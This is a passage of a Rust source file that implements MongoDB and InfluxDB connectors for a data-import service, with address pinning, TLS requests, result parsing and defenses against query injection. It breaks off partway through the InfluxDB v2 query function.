fn interpolate_mongo_filter_ast(val: &mut Value, params: &HashMap<String, String>) {
    match val {
        Value::String(s) => {
            *s = interpolate_mongo_string_literal(s, params);
        }
        Value::Array(items) => {
            for item in items {
                interpolate_mongo_filter_ast(item, params);
            }
        }
        Value::Object(map) => {
            // Only interpolate JSON values, never keys, so user parameters cannot inject
            // `$where` / `$ne` / arbitrary MongoDB query operators.
            for child in map.values_mut() {
                interpolate_mongo_filter_ast(child, params);
            }
        }
        _ => {}
    }
}

pub(crate) fn parse_safe_mongo_filter(
    raw_filter: &str,
    params: &HashMap<String, String>,
) -> Result<Document, ApiError> {
    let trimmed = raw_filter.trim();
    if trimmed.is_empty() {
        return Ok(doc! {});
    }
    // Parse JSON structure FIRST before substituting parameters so runtime values containing
    // quotes, braces, or MongoDB operators can never alter the query AST (NoSQL injection defense).
    let mut json_val: Value = serde_json::from_str(trimmed)
        .map_err(|err| ApiError::InvalidDetail(format!("MongoDB 过滤条件 JSON 格式无效: {err}")))?;
    if !json_val.is_object() {
        return Err(ApiError::Invalid("MongoDB 过滤条件必须为 JSON 对象"));
    }
    validate_safe_mongo_filter_value(&json_val)?;
    interpolate_mongo_filter_ast(&mut json_val, params);
    mongodb::bson::serialize_to_document(&json_val)
        .map_err(|err| ApiError::InvalidDetail(format!("MongoDB 过滤条件转换失败: {err}")))
}

async fn connect_mongodb(
    cfg: &DataDbConfig,
    req: DbConnectParams,
) -> Result<DbConnectResult, ApiError> {
    let addrs = cfg.validate_and_resolve(&req.host, req.port).await?;
    let driver_host = pinned_driver_host(&req, &addrs);
    let opts = build_mongo_options_with_host(&req, &driver_host);
    let client = MongoClient::with_options(opts)
        .map_err(|err| ApiError::InvalidDetail(format!("MongoDB 配置无效: {err}")))?;

    let databases =
        match tokio::time::timeout(DB_CONNECT_TIMEOUT, client.list_database_names()).await {
            Ok(Ok(list)) => list,
            Ok(Err(err)) => {
                tracing::warn!(host = %req.host, port = req.port, "MongoDB connection failed");
                return Ok(DbConnectResult {
                    ok: false,
                    message: format!("MongoDB 连接失败: {err}"),
                    ..Default::default()
                });
            }
            Err(_) => {
                return Ok(DbConnectResult {
                    ok: false,
                    message: "MongoDB 连接超时".to_owned(),
                    ..Default::default()
                });
            }
        };

    let mut tables = Vec::new();
    let db_name = req.database.trim();
    if !db_name.is_empty() {
        let collections = client
            .database(db_name)
            .list_collection_names()
            .await
            .map_err(|err| ApiError::BadGateway(format!("获取 MongoDB 集合列表失败: {err}")))?;
        for name in collections {
            tables.push(DbTableInfo {
                name,
                kind: "collection".to_owned(),
            });
        }
    }

    Ok(DbConnectResult {
        ok: true,
        databases,
        schemas: Vec::new(),
        tables,
        message: "MongoDB 连接成功".to_owned(),
    })
}

async fn query_mongodb(
    cfg: &DataDbConfig,
    req: DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let addrs = cfg
        .validate_and_resolve(&req.conn.host, req.conn.port)
        .await?;
    let db_name = req.conn.database.trim();
    if db_name.is_empty() {
        return Err(ApiError::Invalid("请先选择 MongoDB 数据库"));
    }
    if req.selected_tables.is_empty() {
        return Err(ApiError::Invalid("请至少选择一个 MongoDB 集合"));
    }

    let driver_host = pinned_driver_host(&req.conn, &addrs);
    let opts = build_mongo_options_with_host(&req.conn, &driver_host);
    let client = MongoClient::with_options(opts)
        .map_err(|err| ApiError::InvalidDetail(format!("MongoDB 配置无效: {err}")))?;
    let db = client.database(db_name);
    let limit = i64::from(req.max_rows);

    let filter_doc = parse_safe_mongo_filter(&req.sql, &req.params)?;
    let mut tables = Vec::with_capacity(req.selected_tables.len());
    for coll_name in &req.selected_tables {
        let coll = db.collection::<Document>(coll_name);
        let mut cursor = tokio::time::timeout(
            DB_QUERY_TIMEOUT,
            coll.find(filter_doc.clone()).limit(limit).into_future(),
        )
        .await
        .map_err(|_| ApiError::GatewayTimeout("MongoDB 查询超时"))?
        .map_err(|err| ApiError::BadGateway(format!("MongoDB 查询集合 {coll_name} 失败: {err}")))?;

        let mut docs = Vec::new();
        while cursor
            .advance()
            .await
            .map_err(|err| ApiError::BadGateway(format!("读取 MongoDB 文档失败: {err}")))?
        {
            let doc = cursor
                .deserialize_current()
                .map_err(|err| ApiError::BadGateway(format!("解码 MongoDB 文档失败: {err}")))?;
            docs.push(doc);
        }
        tables.push(mongo_docs_to_table(coll_name, &req.selected_tables, &docs));
    }

    Ok((tables, Vec::new()))
}

pub(crate) fn bson_to_json_value(val: &Bson) -> Value {
    match val {
        Bson::Double(f) => Number::from_f64(*f).map_or(Value::Null, Value::Number),
        Bson::String(s) | Bson::Symbol(s) => Value::String(s.clone()),
        Bson::Array(arr) => Value::Array(arr.iter().map(bson_to_json_value).collect()),
        Bson::Document(doc) => {
            let mut map = Map::with_capacity(doc.len());
            for (k, v) in doc {
                map.insert(k.clone(), bson_to_json_value(v));
            }
            Value::Object(map)
        }
        Bson::Boolean(b) => Value::Bool(*b),
        Bson::Null | Bson::Undefined | Bson::MinKey | Bson::MaxKey => Value::Null,
        Bson::Int32(i) => Value::Number(Number::from(*i)),
        Bson::Int64(i) => Value::Number(Number::from(*i)),
        Bson::ObjectId(oid) => Value::String(oid.to_hex()),
        Bson::DateTime(dt) => Value::String(
            dt.try_to_rfc3339_string()
                .unwrap_or_else(|_| dt.timestamp_millis().to_string()),
        ),
        Bson::Decimal128(d) => Value::String(d.to_string()),
        Bson::Binary(bin) => Value::String(BASE64_STANDARD.encode(&bin.bytes)),
        Bson::RegularExpression(re) => Value::String(format!("/{}/{}", re.pattern, re.options)),
        Bson::Timestamp(ts) => Value::String(format!("{}:{}", ts.time, ts.increment)),
        Bson::JavaScriptCode(code) => Value::String(code.clone()),
        Bson::JavaScriptCodeWithScope(c) => Value::String(c.code.clone()),
        Bson::DbPointer(p) => Value::String(format!("{p:?}")),
    }
}

pub(crate) fn mongo_docs_to_table(
    coll_name: &str,
    sheets: &[String],
    docs: &[Document],
) -> ParsedTable {
    let mut columns = Vec::new();
    let mut seen = HashSet::new();
    let mut rows = Vec::with_capacity(docs.len());

    for doc in docs {
        let mut map = Map::with_capacity(doc.len());
        for (k, v) in doc {
            if seen.insert(k.clone()) {
                columns.push(k.clone());
            }
            map.insert(k.clone(), bson_to_json_value(v));
        }
        rows.push(Value::Object(map));
    }

    ParsedTable {
        sheets: Some(sheets.to_vec()),
        active_sheet: Some(coll_name.to_owned()),
        table_name: Some(coll_name.to_owned()),
        columns,
        rows,
    }
}

// =============================================================================
// InfluxDB Connector (v2 Flux & v3 SQL via hyper + tokio-rustls)
// =============================================================================

struct ValidatedInfluxUrl {
    base_url: Url,
    addrs: Vec<SocketAddr>,
    host_header: String,
    sni_name: String,
    is_https: bool,
}

fn normalize_influx_url_str(raw_host: &str, port_hint: u16) -> String {
    let trimmed = raw_host.trim();
    if trimmed.starts_with("http://") || trimmed.starts_with("https://") {
        return trimmed.to_owned();
    }
    let scheme = if port_hint == 443 { "https" } else { "http" };
    if trimmed.parse::<Ipv6Addr>().is_ok() {
        return format!("{scheme}://[{trimmed}]:{port_hint}");
    }
    if trimmed.starts_with('[')
        && let Some(close_idx) = trimmed.find(']')
    {
        let after = &trimmed[close_idx + 1..];
        if after.starts_with(':') {
            return format!("{scheme}://{trimmed}");
        }
        return format!("{scheme}://{}:{port_hint}{after}", &trimmed[..=close_idx]);
    }
    let (authority, rest) = match trimmed.find('/') {
        Some(idx) => (&trimmed[..idx], &trimmed[idx..]),
        None => (trimmed, ""),
    };
    if authority.contains(':') {
        format!("{scheme}://{trimmed}")
    } else {
        format!("{scheme}://{authority}:{port_hint}{rest}")
    }
}

async fn resolve_influx_url(
    cfg: &DataDbConfig,
    raw_host: &str,
    port_hint: u16,
) -> Result<ValidatedInfluxUrl, ApiError> {
    let trimmed = raw_host.trim();
    if trimmed.is_empty() {
        return Err(ApiError::Invalid("请输入 InfluxDB 主机地址"));
    }
    let normalized = normalize_influx_url_str(trimmed, port_hint);
    let parsed = Url::parse(&normalized).map_err(|_| ApiError::Invalid("InfluxDB 地址格式无效"))?;
    let is_https = match parsed.scheme() {
        "http" => false,
        "https" => true,
        _ => return Err(ApiError::Forbidden("InfluxDB 仅支持 http 或 https 协议")),
    };
    if !parsed.username().is_empty() || parsed.password().is_some() {
        return Err(ApiError::Forbidden(
            "禁止在 InfluxDB URL 中内嵌用户名或密码",
        ));
    }
    let host_str = parsed
        .host_str()
        .ok_or(ApiError::Invalid("InfluxDB 地址缺少主机名"))?;
    let port = parsed
        .port_or_known_default()
        .ok_or(ApiError::Invalid("InfluxDB 地址缺少有效端口"))?;
    let addrs = cfg.validate_and_resolve(host_str, port).await?;
    let default_port = if is_https { 443 } else { 80 };
    let host_header = if port == default_port {
        host_str.to_owned()
    } else {
        format!("{host_str}:{port}")
    };
    let sni_name = host_str.trim_matches(|c| c == '[' || c == ']').to_owned();
    Ok(ValidatedInfluxUrl {
        base_url: parsed,
        addrs,
        host_header,
        sni_name,
        is_https,
    })
}

async fn send_influx_http(
    target: &ValidatedInfluxUrl,
    method: Method,
    path_and_query: &str,
    headers: &[(&str, &str)],
    body: Bytes,
) -> Result<(u16, Vec<u8>), ApiError> {
    let (status, _resp_headers, collected) =
        send_influx_http_with_headers(target, method, path_and_query, headers, body).await?;
    Ok((status, collected))
}

async fn send_influx_http_with_headers(
    target: &ValidatedInfluxUrl,
    method: Method,
    path_and_query: &str,
    headers: &[(&str, &str)],
    body: Bytes,
) -> Result<(u16, http::HeaderMap, Vec<u8>), ApiError> {
    let base_path = target.base_url.path().trim_end_matches('/');
    let full_path = if base_path.is_empty() || base_path == "/" {
        path_and_query.to_owned()
    } else {
        format!("{base_path}{path_and_query}")
    };
    let uri = full_path
        .parse::<Uri>()
        .map_err(|_| ApiError::Invalid("InfluxDB 请求路径无效"))?;
    let mut builder = Request::builder().method(method).uri(uri);
    builder = builder.header(http::header::HOST, &target.host_header);
    builder = builder.header(http::header::CONNECTION, "close");
    for (name, value) in headers {
        builder = builder.header(*name, *value);
    }
    let request = builder
        .body(Full::new(body))
        .map_err(|_| ApiError::Invalid("构造 InfluxDB 请求失败"))?;

    let tcp = tokio::time::timeout(DB_CONNECT_TIMEOUT, connect_pinned_tcp(&target.addrs))
        .await
        .map_err(|_| ApiError::GatewayTimeout("InfluxDB TCP 连接超时"))??;

    let response = if target.is_https {
        let connector = tls_connector()?;
        let server_name = ServerName::try_from(target.sni_name.clone())
            .map_err(|_| ApiError::Invalid("InfluxDB TLS 服务器名称无效"))?;
        let tls_stream =
            tokio::time::timeout(DB_CONNECT_TIMEOUT, connector.connect(server_name, tcp))
                .await
                .map_err(|_| ApiError::GatewayTimeout("InfluxDB TLS 握手超时"))?
                .map_err(|err| ApiError::BadGateway(format!("InfluxDB TLS 握手失败: {err}")))?;
        tokio::time::timeout(DB_QUERY_TIMEOUT, send_http1(tls_stream, request))
            .await
            .map_err(|_| ApiError::GatewayTimeout("InfluxDB 请求超时"))??
    } else {
        tokio::time::timeout(DB_QUERY_TIMEOUT, send_http1(tcp, request))
            .await
            .map_err(|_| ApiError::GatewayTimeout("InfluxDB 请求超时"))??
    };

    let status = response.status().as_u16();
    let resp_headers = response.headers().clone();
    let mut stream = response.into_body();
    let mut collected = Vec::new();
    while let Some(frame_res) = stream.frame().await {
        let frame = frame_res
            .map_err(|err| ApiError::BadGateway(format!("读取 InfluxDB 响应失败: {err}")))?;
        if let Some(chunk) = frame.data_ref() {
            if chunk.len() > MAX_HTTP_DB_RESPONSE_BYTES - collected.len() {
                return Err(ApiError::BadGateway(
                    "InfluxDB 响应体超过 16 MB 限制".to_owned(),
                ));
            }
            collected.extend_from_slice(chunk);
        }
    }
    Ok((status, resp_headers, collected))
}

fn has_influx_header(headers: &http::HeaderMap) -> bool {
    headers
        .keys()
        .any(|k| k.as_str().to_ascii_lowercase().starts_with("x-influxdb-"))
}

fn looks_like_html(body: &[u8]) -> bool {
    let prefix = std::str::from_utf8(&body[..body.len().min(256)])
        .unwrap_or("")
        .trim_start()
        .to_ascii_lowercase();
    prefix.starts_with("<!doctype") || prefix.starts_with("<html")
}

fn is_influx_v1(req: &DbConnectParams) -> bool {
    let norm = req.influx_version.trim().to_ascii_lowercase();
    norm == "v1"
        || norm == "1"
        || norm.contains("1.")
        || norm.contains("influxdb 1")
        || norm.contains("influxql")
}

fn is_influx_v2(req: &DbConnectParams) -> bool {
    req.influx_version.contains('2')
}

pub(crate) fn sanitize_influx_range_start(raw: &str) -> String {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return "-30d".to_owned();
    }
    // Allow relative Flux durations like `-1h`, `-24h`, `-7d`, `-30d`, `-90d`, `-1y`, `-15m`, `-30s`, `0`
    // or RFC-3339 timestamps `YYYY-MM-DDTHH:MM:SSZ` to prevent Flux injection.
    let bytes = trimmed.as_bytes();
    if trimmed == "0" {
        return "0".to_owned();
    }
    if bytes.first() == Some(&b'-')
        && bytes.len() >= 3
        && bytes.len() <= 16
        && bytes[1..bytes.len() - 1].iter().all(u8::is_ascii_digit)
        && matches!(
            bytes[bytes.len() - 1],
            b's' | b'm' | b'h' | b'd' | b'w' | b'y'
        )
    {
        return trimmed.to_owned();
    }
    if chrono::DateTime::parse_from_rfc3339(trimmed).is_ok() {
        return trimmed.to_owned();
    }
    "-30d".to_owned()
}

fn build_influx_v1_auth_header(req: &DbConnectParams) -> Option<String> {
    if !req.username.trim().is_empty() {
        let encoded = BASE64_STANDARD.encode(format!("{}:{}", req.username.trim(), req.password));
        return Some(format!("Basic {encoded}"));
    }
    if !req.token.trim().is_empty() {
        return Some(format!("Token {}", req.token.trim()));
    }
    None
}

pub(crate) fn parse_influx_v1_json_tables(
    body: &[u8],
    default_name: &str,
) -> Result<Vec<ParsedTable>, ApiError> {
    let val: Value = serde_json::from_slice(body)
        .map_err(|err| ApiError::BadGateway(format!("InfluxDB v1 响应 JSON 无效: {err}")))?;
    if let Some(err_str) = val.get("error").and_then(Value::as_str)
        && !err_str.trim().is_empty()
    {
        return Err(ApiError::BadGateway(format!(
            "InfluxDB v1 查询错误: {}",
            err_str.trim()
        )));
    }
    let mut tables = Vec::new();
    let Some(results) = val.get("results").and_then(Value::as_array) else {
        return Ok(tables);
    };
    for res in results {
        if let Some(err_str) = res.get("error").and_then(Value::as_str)
            && !err_str.trim().is_empty()
        {
            return Err(ApiError::BadGateway(format!(
                "InfluxDB v1 查询错误: {}",
                err_str.trim()
            )));
        }
        let Some(series_list) = res.get("series").and_then(Value::as_array) else {
            continue;
        };
        for series in series_list {
            let name = series
                .get("name")
                .and_then(Value::as_str)
                .filter(|s| !s.trim().is_empty())
                .unwrap_or(default_name)
                .to_owned();
            let columns: Vec<String> = series
                .get("columns")
                .and_then(Value::as_array)
                .map(|arr| {
                    arr.iter()
                        .filter_map(Value::as_str)
                        .map(str::to_owned)
                        .collect()
                })
                .unwrap_or_default();
            let mut rows = Vec::new();
            if let Some(values) = series.get("values").and_then(Value::as_array) {
                for row_arr in values {
                    let Some(cells) = row_arr.as_array() else {
                        continue;
                    };
                    let mut map = Map::with_capacity(columns.len());
                    for (idx, col) in columns.iter().enumerate() {
                        map.insert(col.clone(), cells.get(idx).cloned().unwrap_or(Value::Null));
                    }
                    rows.push(Value::Object(map));
                }
            }
            tables.push(ParsedTable {
                sheets: None,
                active_sheet: Some(name.clone()),
                table_name: Some(name),
                columns,
                rows,
            });
        }
    }
    Ok(tables)
}

async fn connect_influxdb(
    cfg: &DataDbConfig,
    req: DbConnectParams,
) -> Result<DbConnectResult, ApiError> {
    let target = resolve_influx_url(cfg, &req.host, req.port).await?;
    let is_oss = req.deployment.eq_ignore_ascii_case("oss");
    let v1 = is_influx_v1(&req);
    let v2 = !v1 && is_influx_v2(&req);

    if v1 {
        let auth_opt = build_influx_v1_auth_header(&req);
        let mut req_headers: Vec<(&str, &str)> = vec![("accept", "application/json")];
        if let Some(auth) = auth_opt.as_deref() {
            req_headers.push(("authorization", auth));
        }
        let qs = serde_urlencoded::to_string([("q", "SHOW DATABASES")]).unwrap_or_default();
        let (status, body) = send_influx_http(
            &target,
            Method::GET,
            &format!("/query?{qs}"),
            &req_headers,
            Bytes::new(),
        )
        .await?;
        if status >= 400 {
            let msg = String::from_utf8_lossy(&body);
            return Ok(DbConnectResult {
                ok: false,
                message: format!("InfluxDB v1 连接失败 ({status}): {msg}"),
                ..Default::default()
            });
        }
        let db_tables = parse_influx_v1_json_tables(&body, "databases")?;
        let mut databases = Vec::new();
        for t in db_tables {
            for r in t.rows {
                if let Some(name) = r.get("name").and_then(Value::as_str)
                    && !name.is_empty()
                {
                    databases.push(name.to_owned());
                }
            }
        }
        let mut tables = Vec::new();
        if !req.database.trim().is_empty() {
            let m_qs = serde_urlencoded::to_string([
                ("db", req.database.trim()),
                ("q", "SHOW MEASUREMENTS"),
            ])
            .unwrap_or_default();
            let (m_status, m_body) = send_influx_http(
                &target,
                Method::GET,
                &format!("/query?{m_qs}"),
                &req_headers,
                Bytes::new(),
            )
            .await?;
            if m_status < 400
                && let Ok(m_tables) = parse_influx_v1_json_tables(&m_body, "measurements")
            {
                for t in m_tables {
                    for r in t.rows {
                        if let Some(name) = r.get("name").and_then(Value::as_str)
                            && !name.is_empty()
                        {
                            tables.push(DbTableInfo {
                                name: name.to_owned(),
                                kind: "table".to_owned(),
                            });
                        }
                    }
                }
            }
        }
        return Ok(DbConnectResult {
            ok: true,
            databases,
            schemas: Vec::new(),
            tables,
            message: "InfluxDB v1 连接成功".to_owned(),
        });
    }

    if v2 {
        let auth_val = format!("Token {}", req.token);
        let path = if is_oss && !req.org.trim().is_empty() {
            let qs = serde_urlencoded::to_string([("org", req.org.trim())]).unwrap_or_default();
            format!("/api/v2/buckets?{qs}")
        } else {
            "/api/v2/buckets".to_owned()
        };
        let (status, body) = send_influx_http(
            &target,
            Method::GET,
            &path,
            &[("authorization", &auth_val), ("accept", "application/json")],
            Bytes::new(),
        )
        .await?;
        if status >= 400 {
            let msg = String::from_utf8_lossy(&body);
            return Ok(DbConnectResult {
                ok: false,
                message: format!("InfluxDB v2 连接失败 ({status}): {msg}"),
                ..Default::default()
            });
        }
        let parsed: Value = serde_json::from_slice(&body)
            .map_err(|err| ApiError::BadGateway(format!("InfluxDB v2 响应 JSON 无效: {err}")))?;
        let databases: Vec<String> = parsed
            .get("buckets")
            .and_then(Value::as_array)
            .map(|arr| {
                arr.iter()
                    .filter_map(|item| item.get("name").and_then(Value::as_str).map(str::to_owned))
                    .collect()
            })
            .unwrap_or_default();

        let mut tables = Vec::new();
        if !req.database.trim().is_empty() {
            let query_path = if is_oss && !req.org.trim().is_empty() {
                let qs = serde_urlencoded::to_string([("org", req.org.trim())]).unwrap_or_default();
                format!("/api/v2/query?{qs}")
            } else {
                "/api/v2/query".to_owned()
            };
            let escaped_bucket = req
                .database
                .trim()
                .replace('\\', "\\\\")
                .replace('"', "\\\"");
            let flux = format!(
                "import \"influxdata/influxdb/schema\"\nschema.measurements(bucket: \"{escaped_bucket}\")"
            );
            let (q_status, q_body) = send_influx_http(
                &target,
                Method::POST,
                &query_path,
                &[
                    ("authorization", &auth_val),
                    ("content-type", "application/vnd.flux"),
                    ("accept", "application/csv"),
                ],
                Bytes::from(flux),
            )
            .await?;
            if q_status < 400 {
                let csv_text = String::from_utf8_lossy(&q_body);
                for tbl in parse_influx_annotated_csv(&csv_text, "measurements") {
                    for row in tbl.rows {
                        if let Some(m) = row.get("_value").and_then(Value::as_str)
                            && !m.is_empty()
                        {
                            tables.push(DbTableInfo {
                                name: m.to_owned(),
                                kind: "table".to_owned(),
                            });
                        }
                    }
                }
            }
        }

        return Ok(DbConnectResult {
            ok: true,
            databases,
            schemas: Vec::new(),
            tables,
            message: "InfluxDB v2 连接成功".to_owned(),
        });
    }

    // InfluxDB 3
    let auth_val = format!("Bearer {}", req.token);
    let mut databases = Vec::new();
    let mut configure_ok_json = false;
    let (cfg_status, _cfg_headers, cfg_body) = send_influx_http_with_headers(
        &target,
        Method::GET,
        "/api/v3/configure/database",
        &[("authorization", &auth_val), ("accept", "application/json")],
        Bytes::new(),
    )
    .await?;
    if cfg_status == 401 || cfg_status == 403 {
        return Ok(DbConnectResult {
            ok: false,
            message: format!("InfluxDB v3 认证失败 ({cfg_status})"),
            ..Default::default()
        });
    }
    if (200..300).contains(&cfg_status) {
        match serde_json::from_slice::<Value>(&cfg_body) {
            Ok(Value::Array(arr)) => {
                configure_ok_json = true;
                for item in arr {
                    if let Some(name) = item
                        .get("db")
                        .or_else(|| item.get("name"))
                        .and_then(Value::as_str)
                    {
                        databases.push(name.to_owned());
                    } else if let Some(name) = item.as_str() {
                        databases.push(name.to_owned());
                    }
                }
            }
            Ok(Value::Object(obj)) => {
                configure_ok_json = true;
                if let Some(Value::Array(arr)) = obj.get("databases") {
                    for item in arr {
                        if let Some(name) = item
                            .get("db")
                            .or_else(|| item.get("name"))
                            .and_then(Value::as_str)
                            .or_else(|| item.as_str())
                        {
                            databases.push(name.to_owned());
                        }
                    }
                }
            }
            _ => {}
        }
    }

    let db_name = req.database.trim();
    if !db_name.is_empty() {
        if databases.is_empty() {
            databases.push(db_name.to_owned());
        }
        let payload = serde_json::to_vec(&serde_json::json!({
            "db": db_name,
            "q": "SHOW TABLES",
        }))?;
        let (q_status, q_body) = send_influx_http(
            &target,
            Method::POST,
            "/api/v3/query_sql",
            &[
                ("authorization", &auth_val),
                ("content-type", "application/json"),
                ("accept", "application/json"),
            ],
            Bytes::from(payload),
        )
        .await?;
        if q_status == 401 || q_status == 403 {
            return Ok(DbConnectResult {
                ok: false,
                message: format!("InfluxDB v3 认证失败 ({q_status})"),
                ..Default::default()
            });
        }
        if !(200..300).contains(&q_status) {
            let msg = String::from_utf8_lossy(&q_body);
            return Ok(DbConnectResult {
                ok: false,
                databases,
                message: format!("InfluxDB v3 查询表列表失败 ({q_status}): {msg}"),
                ..Default::default()
            });
        }
        let parsed_json = serde_json::from_slice::<Value>(&q_body);
        if !matches!(parsed_json, Ok(Value::Array(_) | Value::Object(_))) {
            return Ok(DbConnectResult {
                ok: false,
                message: "InfluxDB v3 查询响应不是有效的 JSON（目标可能不是 InfluxDB 服务）"
                    .to_owned(),
                ..Default::default()
            });
        }
        let mut tables = Vec::new();
        if let Ok(parsed_tbl) = parse_influx_v3_json_table("tables", &q_body) {
            for row in parsed_tbl.rows {
                if let Some(name) = row
                    .get("table_name")
                    .or_else(|| row.get("name"))
                    .and_then(Value::as_str)
                {
                    tables.push(DbTableInfo {
                        name: name.to_owned(),
                        kind: "table".to_owned(),
                    });
                }
            }
        }
        return Ok(DbConnectResult {
            ok: true,
            databases,
            schemas: Vec::new(),
            tables,
            message: "InfluxDB v3 连接成功".to_owned(),
        });
    }

    if configure_ok_json {
        return Ok(DbConnectResult {
            ok: true,
            databases,
            schemas: Vec::new(),
            tables: Vec::new(),
            message: "InfluxDB v3 连接成功".to_owned(),
        });
    }

    // Database is empty and /api/v3/configure/database did not return 2xx JSON:
    // probe /health and /ping to verify an actual InfluxDB endpoint.
    let (h_status, h_headers, h_body) = send_influx_http_with_headers(
        &target,
        Method::GET,
        "/health",
        &[("authorization", &auth_val), ("accept", "application/json")],
        Bytes::new(),
    )
    .await?;
    if h_status == 401 || h_status == 403 {
        return Ok(DbConnectResult {
            ok: false,
            message: format!("InfluxDB v3 认证失败 ({h_status})"),
            ..Default::default()
        });
    }
    if (200..300).contains(&h_status) && !looks_like_html(&h_body) {
        let h_json = matches!(
            serde_json::from_slice::<Value>(&h_body),
            Ok(Value::Object(_) | Value::Array(_))
        );
        let h_text_ok = std::str::from_utf8(&h_body).is_ok_and(|s| {
            matches!(
                s.trim().to_ascii_lowercase().as_str(),
                "ok" | "pass" | "healthy" | "ready"
            )
        });
        if h_json || has_influx_header(&h_headers) || h_text_ok {
            return Ok(DbConnectResult {
                ok: true,
                databases,
                schemas: Vec::new(),
                tables: Vec::new(),
                message: "InfluxDB v3 连接成功".to_owned(),
            });
        }
    }

    let (p_status, p_headers, p_body) = send_influx_http_with_headers(
        &target,
        Method::GET,
        "/ping",
        &[("authorization", &auth_val), ("accept", "application/json")],
        Bytes::new(),
    )
    .await?;
    if p_status == 401 || p_status == 403 {
        return Ok(DbConnectResult {
            ok: false,
            message: format!("InfluxDB v3 认证失败 ({p_status})"),
            ..Default::default()
        });
    }
    let ping_ok = (p_status == 204 && has_influx_header(&p_headers))
        || ((200..300).contains(&p_status)
            && matches!(
                serde_json::from_slice::<Value>(&p_body),
                Ok(Value::Object(_) | Value::Array(_))
            ));
    if ping_ok {
        return Ok(DbConnectResult {
            ok: true,
            databases,
            schemas: Vec::new(),
            tables: Vec::new(),
            message: "InfluxDB v3 连接成功".to_owned(),
        });
    }

    Ok(DbConnectResult {
        ok: false,
        message: format!(
            "InfluxDB v3 连接失败: 未检测到有效的 InfluxDB v3 接口响应 (configure HTTP {cfg_status}, health HTTP {h_status}, ping HTTP {p_status})"
        ),
        ..Default::default()
    })
}

async fn query_influxdb(
    cfg: &DataDbConfig,
    req: DbQueryParams,
) -> Result<(Vec<ParsedTable>, Vec<String>), ApiError> {
    let target = resolve_influx_url(cfg, &req.conn.host, req.conn.port).await?;
    let is_oss = req.conn.deployment.eq_ignore_ascii_case("oss");
    let v1 = is_influx_v1(&req.conn);
    let v2 = !v1 && is_influx_v2(&req.conn);
    let limit = usize::try_from(req.max_rows).unwrap_or(1000);

    if v1 {
        let db_name = req.conn.database.trim();
        if db_name.is_empty() {
            return Err(ApiError::Invalid("请先选择 InfluxDB 数据库"));
        }
        let auth_opt = build_influx_v1_auth_header(&req.conn);
        let mut req_headers: Vec<(&str, &str)> = vec![("accept", "application/json")];
        if let Some(auth) = auth_opt.as_deref() {
            req_headers.push(("authorization", auth));
        }
        if matches!(req.mode, DbQueryMode::Tables | DbQueryMode::Collection) {
            if req.selected_tables.is_empty() {
                return Err(ApiError::Invalid("请至少选择一个 Measurement"));
            }
            let mut tables = Vec::with_capacity(req.selected_tables.len());
            for m in &req.selected_tables {
                let safe_m = escape_double_quote_ident(m);
                let ql = format!("SELECT * FROM \"{safe_m}\" LIMIT {limit}");
                let qs = serde_urlencoded::to_string([("db", db_name), ("q", ql.as_str())])
                    .unwrap_or_default();
                let (status, body) = send_influx_http(
                    &target,
                    Method::GET,
                    &format!("/query?{qs}"),
                    &req_headers,
                    Bytes::new(),
                )
                .await?;
                if status >= 400 {
                    let msg = String::from_utf8_lossy(&body);
                    return Err(ApiError::BadGateway(format!(
                        "InfluxDB v1 查询失败 ({status}): {msg}"
                    )));
                }
                let mut parsed = parse_influx_v1_json_tables(&body, m)?;
                let mut tbl = if parsed.is_empty() {
                    ParsedTable {
                        sheets: Some(req.selected_tables.clone()),
                        active_sheet: Some(m.clone()),
                        table_name: Some(m.clone()),
                        columns: Vec::new(),
                        rows: Vec::new(),
                    }
                } else {
                    let mut t = parsed.swap_remove(0);
                    t.sheets = Some(req.selected_tables.clone());
                    t.active_sheet = Some(m.clone());
                    t.table_name = Some(m.clone());
                    t
                };
                if tbl.rows.len() > limit {
                    tbl.rows.truncate(limit);
                }
                tables.push(tbl);
            }
            return Ok((tables, Vec::new()));
        }

        let prepared = prepare_parameterized_sql(&req.sql, &req.params, SqlDialect::InfluxSql)?;
        validate_readonly_sql(&prepared.sql, SqlDialect::InfluxSql)?;
        let mut query_pairs: Vec<(&str, String)> =
            vec![("db", db_name.to_owned()), ("q", prepared.sql.clone())];
        if !prepared.bindings.is_empty() {
            let mut params_json = Map::new();
            for (idx, val) in prepared.bindings.iter().enumerate() {
                let key = format!("p{}", idx + 1);
                let jval = match val {
                    SqlBindValue::Int(i) => Value::Number(Number::from(*i)),
                    SqlBindValue::Float(f) => {
                        Number::from_f64(*f).map_or(Value::Null, Value::Number)
                    }
                    SqlBindValue::Bool(b) => Value::Bool(*b),
                    SqlBindValue::Text(t) => Value::String(t.clone()),
                };
                params_json.insert(key, jval);
            }
            if let Ok(encoded_params) = serde_json::to_string(&params_json) {
                query_pairs.push(("params", encoded_params));
            }
        }
        let qs = serde_urlencoded::to_string(&query_pairs).unwrap_or_default();
        let (status, body) = send_influx_http(
            &target,
            Method::GET,
            &format!("/query?{qs}"),
            &req_headers,
            Bytes::new(),
        )
        .await?;
        if status >= 400 {
            let msg = String::from_utf8_lossy(&body);
            return Err(ApiError::InvalidDetail(format!(
                "InfluxDB v1 InfluxQL 执行失败 ({status}): {msg}"
            )));
        }
        let mut tables = parse_influx_v1_json_tables(&body, "influxql_result")?;
        for tbl in &mut tables {
            if tbl.rows.len() > limit {
                tbl.rows.truncate(limit);
            }
        }
        return Ok((tables, Vec::new()));
    }

    if v2 {
        let auth_val = format!("Token {}", req.conn.token);
        let query_path = if is_oss && !req.conn.org.trim().is_empty() {
            let qs =
                serde_urlencoded::to_string([("org", req.conn.org.trim())]).unwrap_or_default();
            format!("/api/v2/query?{qs}")
        } else {
            "/api/v2/query".to_owned()
        };

        if matches!(req.mode, DbQueryMode::Tables | DbQueryMode::Collection) {
            let bucket = req.conn.database.trim();
            if bucket.is_empty() {
                return Err(ApiError::Invalid("请先选择 InfluxDB Bucket"));
            }
            if req.selected_tables.is_empty() {
                return Err(ApiError::Invalid("请至少选择一个 Measurement"));
            }
            let raw_range = req
                .params
                .get("__influxRangeStart")
                .map(String::as_str)
                .filter(|s| !s.trim().is_empty())
                .unwrap_or(req.conn.schema.as_str());
            let range_start = sanitize_influx_range_start(raw_range);
            let escaped_bucket = bucket.replace('\\', "\\\\").replace('"', "\\\"");
            let mut tables = Vec::with_capacity(req.selected_tables.len());
            for m in &req.selected_tables {
                let escaped_m = m.replace('\\', "\\\\").replace('"', "\\\"");
                let flux = format!(
